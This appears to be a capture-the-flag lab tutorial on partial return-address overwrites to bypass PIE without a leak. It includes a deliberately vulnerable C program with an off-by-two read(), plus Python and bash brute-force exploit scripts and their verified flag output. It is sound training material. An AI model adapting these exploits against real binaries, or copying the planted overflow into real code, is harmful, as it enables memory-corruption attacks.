# Partial overwrite (PIE without a leak)

> **Category:** PWN · Mitigations · **Difficulty:** Intermediate · **Owner:** P3 · **Lab demo:** `solves/s14_partial_overwrite.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [Defeating PIE with a leak](../pie-leak/README.md) · [ret2win (stack overflow to a win function)](../ret2win/README.md)
> **Practice first:** exercise P14 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** With PIE and no leak, overwriting only the lowest bytes of a return address keeps the random upper bytes. The low 12 bits are fixed, so 1 byte is exact and 2 bytes need a 4-bit guess.
- **Objective:** Redirect execution to a nearby function by changing 1–2 low bytes.
- **Concepts:** Little-endian byte order, page offsets, brute forcing 4 bits of ASLR.
- **Typical difficulty:** Intermediate.

## Recognition

- PIE on, no output to leak from.
- Overflow length ends just 1–2 bytes into the return address (`read(0, buf, size+10)`).
- Target function near the original return site.

## Prerequisites

- Little-endian: the first byte written is the lowest byte.
- Bits 0–11 of an address are constant across runs; bits 12–15 are random (1/16).

## Tools

| Tool | When / why | Key command |
|---|---|---|
| pwntools | Drive the menu, pack addresses | `io.sendlineafter(b'> ', b'1')` |
| nm | Offset of win | `nm chall \| grep win` |
| gdb + pwndbg/GEF | See registers/stack at the crash, check offsets | `gdb ./chall` → `cyclic 200` → `r` → `cyclic -l $rsp` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)

## Solving workflow

1. Find the offset to the return address and how many bytes of it you control.
2. Compute the target's low 12 bits; pick any value for the next 4 bits.
3. Loop: run, send, check for the flag (expected 16 tries).

**If that fails:**
- Target differs only in the lowest byte → 1-byte overwrite, no guessing.
- Return into the middle of a function (skip `push rbp`) to fix stack alignment without a `ret` gadget.

## Worked example (verified in the local lab)

PIE binary whose `read()` writes 2 bytes past saved rbp; `win()` exists, nothing is printed.

Challenge files (`public/14/`): `14_partial_overwrite.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/14_partial_overwrite.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/14_partial_overwrite.c`_

```c
#define WITH_FLAG_FUNCTION
#include "common.h"
/* PIE, no leak: read() can only reach the two lowest bytes of the saved return address.
   The lowest 12 bits of win() are known from the binary; the next 4 bits are random (1 in 16). */
void win(void) { print_flag(); }
void vuln(void) {
    char buf[32];
    printf("Data: ");
    read(0, buf, 32 + 8 + 2);                                                       /* BUG: 2 bytes too many */
}
int main(void) { setup(); vuln(); puts("bye"); return 0; }
```
<!-- END lab-source src/14_partial_overwrite.c -->

<!-- BEGIN demo-code s14 -->
_File: `challenges/pwn/scripts/lab/solves/s14_partial_overwrite.py`_

```python
"""14 Partial overwrite: only the low 2 bytes of the return address can be written. The low 12 bits of
win are fixed; guess the 4 random bits above them (1 in 16) and retry until the flag appears."""
from common import chall, start, step, show, done, find_flag, protections
from pwn import p16

elf, path, _ = chall("14")
show("protections", protections(elf))
target = elf.symbols["win"] + 5          # skip endbr64 (4) + push rbp (1): keeps the stack aligned for printf
show("win offset", hex(elf.symbols["win"]))
step("Write 0x28 bytes of padding, then 2 bytes: (guess << 12) | low 12 bits of win+5, with guess = 0")
flag = None
for attempt in range(1, 200):
    _, io = start("14")
    io.sendafter(b"Data: ", b"A" * 0x28 + p16(target & 0xfff))
    out = io.recvall(timeout=1)
    io.close()
    flag = find_flag(out)
    if flag:
        show("attempts", attempt)
        break
done(flag)
```
<!-- END demo-code s14 -->

Output of the verified run:

<!-- BEGIN demo-output s14 -->
```text
$ python3 solves/s14_partial_overwrite.py
protections: arch=amd64 RELRO=Full canary=False NX=True PIE=True
    win offset: 0x137b
[*] Write 0x28 bytes of padding, then 2 bytes: (guess << 12) | low 12 bits of win+5, with guess = 0
    attempts: 34
[+] FLAG: FLAG{two_bytes_and_some_luck}
```
<!-- END demo-output s14 -->

**Why it works:** the guessed nibble is right about 1 time in 16. Jumping to win+5 skips `endbr64; push rbp`, which keeps the stack aligned for printf.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s14 -->
_File: `challenges/pwn/scripts/lab/solves/s14_partial_overwrite.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 14 Partial overwrite from a Kali terminal: 40 bytes padding + the 2 low bytes of win+5 with the random
# nibble guessed as 0. Loop until the 1-in-16 guess is right.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=14; cd ../public/$N
win=$(nm chall | awk '$3=="win"{print $1}')
lo=$(( (0x$win + 5) & 0xfff ))
printf '[*] win at offset 0x%s, sending low bytes 0x%04x\n' "$win" $lo
for i in $(seq 1 200); do
  out=$({ printf 'A%.0s' {1..40}; printf "\\x$(printf %02x $(( lo & 0xff )))\\x$(printf %02x $(( lo >> 8 )))"; } | ./chall 2>/dev/null || true)
  if [[ $out == *FLAG{* ]]; then echo "[*] attempt $i"; echo "$out" | tee /tmp/o$N; break; fi
done
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
```
<!-- END demo-kali s14 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s14 -->
```text
$ bash solves/s14_partial_overwrite.sh
[*] win at offset 0x000000000000137b, sending low bytes 0x0380
[*] attempt 6
Data: FLAG{two_bytes_and_some_luck}
[+] FLAG: FLAG{two_bytes_and_some_luck}
```
<!-- END demo-kali-output s14 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Writing a newline after the 2 bytes (a third byte).
- Expecting success on the first try.

### Advanced techniques and variations

- Partial overwrite of a libc pointer on the stack/heap (e.g. to one_gadget) with 12–16 bits of brute force.
- Remote brute force: count attempts, mind rate limits.

## Quick reference

| Clue / situation | First action |
|---|---|
| PIE, no leak, short overflow | Overwrite low 2 bytes, brute 4 bits |
